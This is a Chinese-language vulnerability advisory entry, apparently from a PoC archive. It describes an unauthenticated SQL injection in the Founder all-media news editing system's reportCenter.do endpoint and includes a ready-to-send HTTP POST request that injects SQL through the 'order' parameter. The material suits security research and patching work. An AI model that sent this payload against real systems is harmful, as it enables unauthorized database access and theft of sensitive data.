---
title: 方正畅享全媒体新闻采编系统 reportCenter.do存在SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 方正
product: 方正畅享全媒体新闻采编系统
published: '2024-12-18'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-8624.html
biupoc_url: https://poc.biu.life/ti/oGHHiRwsqy4L9fIZs8TZtXp8YLgAJwGtH4mi1R1BCeJ-A2tyiQNYEruM5AsM0rRK4w-dUZG2ID9noHGBx0aSVbSx_Vkh8A2N2TgA_pCbpb97eWb2OaMJbsLGadSbEli23tO-ePDrow
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%96%B9%E6%AD%A3%E5%85%A8%E5%AA%92%E4%BD%93/%E6%96%B9%E6%AD%A3%E7%95%85%E4%BA%AB%E5%85%A8%E5%AA%92%E4%BD%93%E6%96%B0%E9%97%BB%E9%87%87%E7%BC%96%E7%B3%BB%E7%BB%9FreportCenter.do%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3645158.html
- https://cn-sec.com/archives/3548048.html
- https://cn-sec.com/archives/3531378.html
- https://gitea.com/Run0nceEx/POC
- https://cn-sec.com/archives/tag/reportcenter
- https://www.tutusec.com/1064.html
---

# 方正畅享全媒体新闻采编系统 reportCenter.do存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/oGHHiRwsqy4L9fIZs8TZtXp8YLgAJwGtH4mi1R1BCeJ-A2tyiQNYEruM5AsM0rRK4w-dUZG2ID9noHGBx0aSVbSx_Vkh8A2N2TgA_pCbpb97eWb2OaMJbsLGadSbEli23tO-ePDrow) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：方正畅享全媒体新闻采编系统
- **收录日期**：2024-12-18
- **PoC 状态**：Public

## 描述

方正全媒体新闻采编系统是一个面向媒体深度融合的技术平台。它基于大数据和AI技术，集成了指挥中心、采集中心、编辑中心、发布中心、绩效考核中心、资料中心等多个功能。方正畅享全媒体新闻采编系统reportCenter.do存在SQL漏洞，未经身份认证的攻击者可以利用此漏洞获取敏感信息。

## PoC

```http
POST /newsedit/report/reportCenter.do HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9,en;q=0.8
Content-Type: application/x-www-form-urlencoded
Connection: close
 
type=paperLayoutList&paperDate=2023-1-1&token=1&pageNo=1&pageSize=1&order=x' THEN 5 ELSE 5 END) AS status from (select '1x' as SYS_CURRENTSTATUS) d) tmp where cast(@@version as int)=5-- a
```

独立文件：[`pocs/2024/2024_方正畅享全媒体新闻采编系统-reportcenter-do存在sql注入漏洞.http`](../../pocs/2024/2024_方正畅享全媒体新闻采编系统-reportcenter-do存在sql注入漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2024-8624.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%96%B9%E6%AD%A3%E5%85%A8%E5%AA%92%E4%BD%93/%E6%96%B9%E6%AD%A3%E7%95%85%E4%BA%AB%E5%85%A8%E5%AA%92%E4%BD%93%E6%96%B0%E9%97%BB%E9%87%87%E7%BC%96%E7%B3%BB%E7%BB%9FreportCenter.do%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3645158.html
- https://cn-sec.com/archives/3548048.html
- https://cn-sec.com/archives/3531378.html
- https://gitea.com/Run0nceEx/POC
- https://cn-sec.com/archives/tag/reportcenter
- https://www.tutusec.com/1064.html
